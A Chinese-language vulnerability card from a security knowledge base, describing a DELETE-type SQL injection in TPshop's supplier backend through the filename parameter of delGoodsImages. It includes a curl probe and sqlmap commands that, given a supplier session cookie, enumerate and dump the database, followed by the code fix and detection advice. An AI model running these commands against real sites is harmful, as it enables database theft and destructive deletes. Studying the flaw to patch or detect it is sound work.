---
id: web-generic-sqli-tpshop-supplier-delgoodsimages-filename-delete
title: TPshop 供应商后台 delGoodsImages 的 filename 直接拼入 where 字符串：DELETE 型 SQL 注入（登录供应商后 sqlmap 跑库）
type: scenario
domain: web
path: web/generic/sqli
technique: tpshop-supplier-delgoodsimages-filename-sqli
tags:
- sqli
- php
- thinkphp
- tpshop
- delete-injection
- string-concat
- sqlmap
- authenticated
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1247
  verified_at: '2026-12-14T12:11:11+08:00'
  notes: 已对照原文核对：delGoodsImages 源码 $path=I('filename','') 后 where("image_url = '$path'")->delete()、单引号报错 SQLSTATE[42000]、sqlmap 三条命令与 tpshop3.0 库名、修复为两参数 where 均与截图一致；原文正文写 47/48 行而截图实为 346-350 行，卡片按截图取 346-350；未实机复现（需供应商后台会话，DELETE 注入有误删风险）。
url: /docs/web/generic/sqli/web-generic-sqli-tpshop-supplier-delgoodsimages-filename-delete/
draft: false
kb_aliases:
- TPshop 供应商后台注入
- delGoodsImages 注入
- filename 删除型注入
- image_url where 字符串拼接
- TPshop delete 注入
---

## 一句话结论

TPshop 供应商后台 `Application/supplier/Controller/Goods.php` 的 `delGoodsImages()` 用 `$path = I('filename','')` 取参后直接拼进 `where("image_url = '$path'")` 再 `delete()`，构成 DELETE 型 SQL 注入；登录供应商后台后访问 `/index.php/Supplier/goods/delGoodsImages/filename/1'` 即触发 SQL 报错，用 sqlmap 在参数后加 `*` 即可枚举/导出数据库。

## 原理

- 控制器方法（约 346–350 行）：`public function delGoodsImages() { $path = I('filename',''); M('goods_images')->where("image_url = '$path'")->delete(); }`。
- ThinkPHP 3.x 的 `I()` 只做输入过滤（默认 htmlspecialchars 等），并不防 SQL 注入；`where("image_url = '$path'")` 是字符串条件，会原样拼进 SQL。
- 最终语句形如 `DELETE FROM goods_images WHERE image_url = '<注入点>'`；参数被单引号包裹，注入点在引号内，报错页可直接看到 `SQLSTATE[42000]: Syntax error ...`（ThinkPHP 调试页含完整 SQL 与调用栈），便于确认。
- 因为是 DELETE 语句，sqlmap 的布尔/时间盲注与 UNION 需要在语句结构上适配（DELETE 不支持直接 UNION 回显），实际操作时以报错/时间盲注为主；同时探测过程可能命中真实删除逻辑，存在误删业务数据的风险（原文特别提醒“慎用 delete 注入”）。
- 修复：把字符串条件改为两参数形式 `M('goods_images')->where("image_url", $path)->delete();`，由框架对值做参数绑定/转义，使注入点失效。

## 触发条件

- 攻击者拥有 TPshop 供应商后台账号/会话（请求需带 `PHPSESSID`、`admin_type=1` 等后台 Cookie），或已窃取该会话。
- 目标 TPshop 版本包含该供应商控制器且未修复该拼接（原文未标注具体版本）。
- 站点开启调试/错误回显时检测最直接；关闭时可用时间盲注。

## 利用步骤

1. 登录供应商后台，从浏览器复制完整 Cookie（`PHPSESSID`、`admin_type=1`、`workspaceParamSupplier` 等）。
2. 探测：访问 `http://target/index.php/Supplier/goods/delGoodsImages/filename/1'`，出现 SQL 语法错误/ThinkPHP 调试页即确认注入。
3. sqlmap 探测（用 `*` 标记注入点）：
   `sqlmap -u "http://target/index.php/Supplier/goods/delGoodsImages/filename/1*" --cookie "<后台 Cookie>" --random-agent --batch --dbms mysql`
4. 取当前库：追加 `--current-db`；列表：`-D <db> --tables`；按需 `-T <table> --dump`。
5. 注意 DELETE 型语句的执行副作用，尽量用报错/时间盲注，避免构造会真实删除数据的 payload。

## PoC

```bash
# 探测（引号触发 SQL 报错）
curl -s "http://target/index.php/Supplier/goods/delGoodsImages/filename/1'" \
     -H "Cookie: PHPSESSID=<session>; admin_type=1"

# sqlmap（原文用法，Cookie 与库名按实际替换）
sqlmap -u "http://target/index.php/Supplier/goods/delGoodsImages/filename/1*" \
       --cookie "PHPSESSID=<session>; admin_type=1; workspaceParamSupplier=index%7CGoods" \
       --random-agent --batch --dbms mysql --current-db
sqlmap -u "http://target/index.php/Supplier/goods/delGoodsImages/filename/1*" \
       --cookie "PHPSESSID=<session>; admin_type=1" \
       --random-agent --batch --dbms mysql -D tpshop3.0 --tables
```

## 变体与关联

- 同产品另一处注入（订单查询 `order_sn` 数字型 UNION 写 dumpfile）见 [[web-generic-sqli-numeric-order-sn-union-into-dumpfile]]，入口与语句类型不同。
- 其他“删除接口 id/路径参数拼接 where”的 DELETE 型注入见 [[web-generic-sqli-dedecms-v6-sys-admin-user-delete]]、[[web-generic-sqli-yxcms-fragment-delid-in-string-where-dnslog]]。
- 变体：`I()` 过滤后的其他参数（如商品 ID）若同样拼进字符串 where 也存在同类注入，审计时搜索 `where("... $var ...")` 模式。
- 边界：需要供应商后台会话；DELETE 型注入的探测有数据破坏风险，实战需谨慎并优先使用只读/盲注技术。

## 检测与防御

- 检测：`delGoodsImages/filename` 等删除接口参数出现单引号、`and/or`、`sleep(` 等注入特征；ThinkPHP 错误日志中出现语法错误与异常 SQL。
- 修复：where 使用两参数/数组/参数绑定形式，禁止把用户输入拼进字符串条件；对删除类接口做权限与 CSRF 校验。
- 加固：关闭生产环境调试与错误回显；WAF 拦截注入特征；对供应商后台账号做最小权限与登录审计。
